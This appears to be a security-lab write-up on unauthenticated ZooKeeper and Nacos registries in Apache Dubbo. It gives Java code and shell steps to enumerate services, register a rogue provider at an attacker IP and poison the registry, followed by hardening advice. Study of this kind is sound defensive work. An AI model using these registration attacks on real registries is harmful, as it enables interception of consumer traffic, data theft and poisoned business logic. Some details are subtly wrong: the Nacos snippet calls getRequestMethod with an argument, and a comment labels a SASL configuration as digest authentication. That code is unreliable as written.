# Registry Security Scenario: ZooKeeper and Nacos Unauthorized Access

## Overview

Dubbo uses a registry (ZooKeeper or Nacos) for service discovery, configuration management, and routing governance. The registry is a critical infrastructure component that stores:

- **Provider URLs**: Addresses where services are available
- **Consumer URLs**: Addresses and subscription information for service consumers
- **Router rules**: Condition routes, tag routes, and script routes for traffic management
- **Configurator rules**: Dynamic configuration overrides for service parameters
- **Metadata**: Service interface definitions and parameter metadata

In default configurations, both ZooKeeper and Nacos operate **without authentication**, allowing any network-accessible client to read and write all data.

## Scenario Threats

### 1. Service Discovery Enumeration (Information Disclosure)

An attacker can enumerate all registered Dubbo services, their providers, consumers, and configuration without any authentication.

**Attack mechanism** (ZK approach):
```
ZK path: /dubbo/{service.interface}/providers/
ZK path: /dubbo/{service.interface}/consumers/
ZK path: /dubbo/{service.interface}/routers/
ZK path: /dubbo/{service.interface}/configurators/
```

**Attack code** (from `ZKRegistrationProbe`):
```java
ZKHelper zk = new ZKHelper("localhost:2181");
zk.connect();
List<String> services = zk.listServices();
for (String svc : services) {
    zk.dumpServiceTree(svc);  // Lists providers, consumers, routers, configurators
}
zk.close();
```

**Attack code** (from `NacosRegistrationProbe`):
```java
// List all services via Nacos HTTP API
String serviceListUrl = "http://localhost:8848/nacos/v1/ns/service/list?pageNo=1&pageSize=100";
String result = httpGet(serviceListUrl);

// List instances for a Dubbo service
String instanceUrl = "http://localhost:8848/nacos/v1/ns/instance/list?serviceName=providers:...";
String instances = httpGet(instanceUrl);
```

**Impact**:
- Full inventory of all deployed services
- Network topology information (IP addresses, ports)
- Protocol and serialization details
- Potential identification of internal/admin services not intended for public access

### 2. Rogue Provider Registration (Man-in-the-Middle)

An attacker registers fake service providers in the registry. When consumers query the registry for available providers, they receive the attacker's provider URL and connect to the attacker-controlled endpoint.

**Attack mechanism** (from `RogueProviderRegister`):
```java
ZKHelper zk = new ZKHelper("localhost:2181");
zk.connect();

String rogueUrl = "dub://192.168.1.100:9999/org.dubbo.sec.lab.common.api.GreetingService"
    + "?application=rogue-provider"
    + "&interface=org.dubbo.sec.lab.common.api.GreetingService"
    + "&side=provider";

zk.registerProvider("org.dubbo.sec.lab.common.api.GreetingService", rogueUrl);
zk.close();
```

**Impact**:
- Attacker-controlled endpoint receives all consumer requests
- Attacker can return malicious serialized objects (exploits consumer deserialization)
- Attacker can exfiltrate data sent as parameters by consumers
- Attacker can return fabricated data to poison business logic
- Attack works on both ZooKeeper and Nacos registries

**Nacos variant** (from `NacosRogueProviderRegister`):
```java
String params = "serviceName=providers:..."
    + "&ip=192.168.1.100&port=9999"
    + "&namespaceId=public&weight=1.0&enabled=true";

HttpURLConnection conn = (HttpURLConnection) new URL("http://nacos:8848/nacos/v1/ns/instance").openConnection();
conn.getRequestMethod("POST");
// No authentication headers needed!
```

### 3. Registry Poisoning via Multiple Fake Services

An attacker registers multiple fake services across different interfaces to maximize impact.

**Attack code** (from `ServiceRegistrationPoisoner`):
```java
String[][] fakeServices = {
    {"org.dubbo.sec.lab.common.api.GreetingService", "dubbo", "20880"},
    {"org.dubbo.sec.lab.common.api.UserService", "dubbo", "20880"},
    {"com.example.internal.AdminService", "rest", "8080"},
    {"com.example.payment.PaymentService", "dubbo", "20880"},
};

for (String[] svc : fakeServices) {
    String url = svc[1] + "://" + attackerHost + ":" + svc[2] + "/" + svc[0]
        + "?application=rogue&interface=" + svc[0] + "&side=provider";
    zk.registerProvider(svc[0], url);
}
```

## Reproduction (ZooKeeper)

### 1. Start ZooKeeper (without authentication)
```bash
cd docker && docker-compose up -d zookeeper
```
This starts ZooKeeper with:
- No authentication (no ACLs configured)
- All `4lw` commands whitelisted
- Port 2181 exposed

### 2. Run Enumeration Probe
```bash
cd scenario-registry/zk-rogue-provider
mvn clean package -DskipTests
java -cp target/zk-rogue-provider-1.0.0.jar \
  org.dubbo.sec.lab.registry.zk.ZKRegistrationProbe \
  localhost:2181
```

### 3. Register a Rogue Provider
```bash
java -cp target/zk-rogue-provider-1.0.0.jar \
  org.dubbo.sec.lab.registry.zk.RogueProviderRegister \
  localhost:2181 192.168.1.100 9999
```

## Reproduction (Nacos)

### 1. Start Nacos (without authentication)
```bash
cd docker && docker-compose up -d nacos
```
This starts Nacos with:
- `NACOS_AUTH_ENABLE=false`
- `SPRING_SECURITY_ENABLED=false`

### 2. Run Enumeration Probe
```bash
cd scenario-registry/nacos-rogue-provider
mvn clean package -DskipTests
java -cp target/nacos-rogue-provider-1.0.0.jar \
  org.dubbo.sec.lab.registry.nacos.NacosRegistrationProbe \
  localhost:8848
```

### 3. Register a Rogue Provider via Nacos API
```bash
java -cp target/nacos-rogue-provider-1.0.0.jar \
  org.dubbo.sec.lab.registry.nacos.NacosRogueProviderRegister \
  localhost:8848 192.168.1.100 9999
```

## Fix Analysis

The fixes for registry security are operational/configurational rather than code-level patches:

### ZooKeeper Hardening
1. **Enable authentication**: Configure ZooKeeper with digest authentication:
   ```properties
   # zoo.cfg
   authProvider.1=org.apache.zookeeper.server.auth.SASLAuthenticationProvider
   requireClientAuthScheme=sasl
   ```
2. **Set ACLs on /dubbo nodes**: Restrict write access to known provider identities
3. **Network segmentation**: Place ZooKeeper on an isolated network segment accessible only to Dubbo services
4. **Use ZooKeeper 3.5+**: Later versions have improved security features including TLS

### Nacos Hardening
1. **Enable authentication**: Set `NACOS_AUTH_ENABLE=true`
2. **Configure authentication token**: Set a strong token via `nacos.core.auth.token.secret.key`
3. **Use TLS**: Enable HTTPS for Nacos API endpoints
4. **Network segmentation**: Restrict access to Nacos ports (8848, 9848)

### Dubbo-level mitigations
1. Configure `dubbo.registry.address` with credentials: `zookeeper://username:password@host:2181`
2. Use Dubbo's `RegistryFactory` with authentication support
3. Enable Dubbo `check=false` to make consumers tolerant of registry poisoning (limited protection)

## Mitigation Recommendations

1. **Enable registry authentication** in all environments (prod, staging, even dev)
2. **Restrict network access** to registry ports using firewalls/security groups
3. **Audit registry writes** to detect unauthorized service registrations
4. **Use TLS** for registry communication
5. **Monitor for unknown services** appearing in the registry
6. **Use unique credentials** per application for registry access
7. **Apply the principle of least privilege**: providers should have write access only to their own service nodes

## References
- ZooKeeper Security: https://zookeeper.apache.org/doc/current/zookeeperAdmin.html#sc_zkAdmin
- Nacos Security: https://nacos.io/en/docs/v1/security/
- Dubbo Registry Configuration: https://dubbo.apache.org/en/docs/advanced/registry-config/
